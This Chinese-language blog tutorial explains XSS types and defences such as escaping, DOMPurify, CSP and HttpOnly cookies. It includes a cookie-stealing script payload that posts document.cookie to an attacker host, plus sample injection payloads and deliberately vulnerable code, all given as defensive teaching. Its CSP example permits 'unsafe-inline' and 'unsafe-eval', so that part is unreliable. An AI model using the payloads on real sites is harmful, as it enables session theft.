---
title: 'XSS 攻击原理与防御实战'
description: '深入理解跨站脚本攻击（XSS）的原理、类型和防御策略，通过实际案例掌握如何保护 Web 应用'
pubDate: '2024-01-15T00:00:00Z'
tags: ['安全']
---

# XSS 攻击原理与防御实战

跨站脚本攻击（Cross-Site Scripting，XSS）是 Web 应用中最常见的安全漏洞之一。攻击者通过在页面中注入恶意脚本代码，当用户浏览该页面时，恶意代码会在用户浏览器中执行，从而窃取用户敏感信息、劫持会话或进行钓鱼攻击。

## XSS 攻击原理

XSS 攻击的核心在于**未能正确过滤或转义用户输入**，导致恶意代码被浏览器解析为可执行脚本。

### 攻击流程

```
攻击者 → 注入恶意脚本 → 用户访问 → 浏览器执行 → 攻击成功
```

攻击者将恶意代码注入到网页中，当其他用户访问该网页时，嵌入的恶意代码会在用户浏览器中执行，造成各种危害。

## XSS 攻击类型

### 1. 存储型 XSS

存储型 XSS 是最危险的攻击类型。恶意脚本被永久存储在目标服务器的数据库中，所有访问该页面的用户都会受到攻击。

**攻击场景：**

```javascript
// 攻击者在评论区提交恶意脚本
const maliciousComment = `
  <script>
    // 窃取用户 Cookie
    fetch('https://attacker.com/steal?cookie=' + document.cookie);
  </script>
`;

// 服务器未过滤直接存储
await db.comments.insert({ content: maliciousComment });
```

**防御措施：**

```javascript
// 在输出时进行转义
function escapeHtml(text) {
  const div = document.createElement('div');
  div.textContent = text;
  return div.innerHTML;
}

// 使用 DOMPurify 库净化 HTML
import DOMPurify from 'dompurify';

const clean = DOMPurify.sanitize(dirty, {
  ALLOWED_TAGS: ['b', 'i', 'em', 'strong', 'p'],
  ALLOWED_ATTR: ['class']
});
```

### 2. 反射型 XSS

反射型 XSS 攻击将用户输入作为请求参数，服务器将参数原样返回，浏览器解析执行。

**攻击场景：**

```javascript
// URL 参数包含恶意脚本
// https://example.com/search?q=<script>alert('XSS')</script>

// 服务器未过滤直接返回
app.get('/search', (req, res) => {
  const query = req.query.q;
  // 危险：将用户输入直接插入 HTML
  res.send(`<h1>搜索结果: ${query}</h1>`);
});
```

**防御措施：**

```javascript
// 使用模板引擎的自动转义
app.set('view engine', 'ejs');

// 或手动转义
function escapeHtml(str) {
  return str
    .replace(/&/g, '&amp;')
    .replace(/</g, '&lt;')
    .replace(/>/g, '&gt;')
    .replace(/"/g, '&quot;')
    .replace(/'/g, '&#x27;')
    .replace(/\//g, '&#x2F;');
}
```

### 3. DOM 型 XSS

DOM 型 XSS 完全在客户端发生，服务器端无法感知。攻击者利用 JavaScript 操作 DOM 时引入恶意代码。

**攻击场景：**

```javascript
// 页面中的 JavaScript 代码
const params = new URLSearchParams(window.location.search);
const name = params.get('name');

// 危险：直接使用 innerHTML 插入用户输入
document.getElementById('greeting').innerHTML = 
  `欢迎, ${name}!`;

// 攻击 URL: https://example.com/page?name=<img src=x onerror=alert('XSS')>
```

**防御措施：**

```javascript
// 使用 textContent 代替 innerHTML
const params = new URLSearchParams(window.location.search);
const name = params.get('name');

document.getElementById('greeting').textContent = `欢迎, ${name}!`;

// 如果必须使用 innerHTML，先转义
function escape(str) {
  const div = document.createElement('div');
  div.textContent = str;
  return div.innerHTML;
}

document.getElementById('greeting').innerHTML = 
  `欢迎, ${escape(name)}!`;
```

## Content Security Policy (CSP)

CSP 是防止 XSS 攻击的最有效手段之一，通过 HTTP 响应头限制页面可以加载的资源来源。

### 配置示例

```javascript
// 服务器端设置 CSP 头
app.use((req, res, next) => {
  res.setHeader(
    'Content-Security-Policy',
    "default-src 'self';" +
    "script-src 'self' 'unsafe-inline' 'unsafe-eval';" +
    "style-src 'self' 'unsafe-inline';" +
    "img-src 'self' data: https:;" +
    "connect-src 'self' https://api.example.com;" +
    "frame-ancestors 'none';"
  );
  next();
});
```

### CSP 指令说明

| 指令 | 说明 | 示例 |
|------|------|------|
| default-src | 默认资源加载策略 | `default-src 'self'` |
| script-src | JavaScript 来源 | `script-src 'self' https://cdn.example.com` |
| style-src | CSS 样式来源 | `style-src 'self' 'unsafe-inline'` |
| img-src | 图片来源 | `img-src 'self' data: https:` |
| connect-src | Ajax、WebSocket 连接 | `connect-src 'self' https://api.example.com` |
| frame-ancestors | 嵌入框架来源 | `frame-ancestors 'none'` |

## 最佳实践

### 1. 输入验证

```javascript
// 使用 Zod 进行输入验证
import { z } from 'zod';

const UserSchema = z.object({
  username: z.string().min(3).max(20).regex(/^[a-zA-Z0-9_]+$/),
  email: z.string().email(),
  age: z.number().int().min(0).max(150).optional()
});

// 验证输入
const result = UserSchema.safeParse(userInput);
if (!result.success) {
  throw new Error('Invalid input');
}
```

### 2. 输出编码

```javascript
// React 中自动转义
function App() {
  // React 默认对插入的内容进行转义
  const userInput = '<script>alert("XSS")</script>';
  return <div>{userInput}</div>;
  // 输出: &lt;script&gt;alert(&quot;XSS&quot;)&lt;/script&gt;
}

// Vue 中使用 v-text
<template>
  <!-- v-text 会自动转义 -->
  <span v-text="userInput"></span>
  
  <!-- v-html 危险！ -->
  <span v-html="userInput"></span>
</template>
```

### 3. HTTP-only Cookie

```javascript
// 设置 HTTP-only Cookie，防止 JavaScript 读取
res.cookie('sessionId', sessionId, {
  httpOnly: true,
  secure: true,
  sameSite: 'strict'
});
```

## 总结

防御 XSS 攻击需要采取多层策略：

1. **输入验证** - 严格验证用户输入的格式和内容
2. **输出编码** - 在输出时对数据进行适当的转义
3. **使用安全 API** - 优先使用 textContent、v-text 等安全 API
4. **启用 CSP** - 配置 Content-Security-Policy 头
5. **HTTP-only Cookie** - 保护敏感 Cookie 不被 JavaScript 访问
6. **定期审计** - 使用安全工具定期扫描 XSS 漏洞

记住：**永远不要相信用户输入**，对所有用户输入都要进行严格的验证和转义。
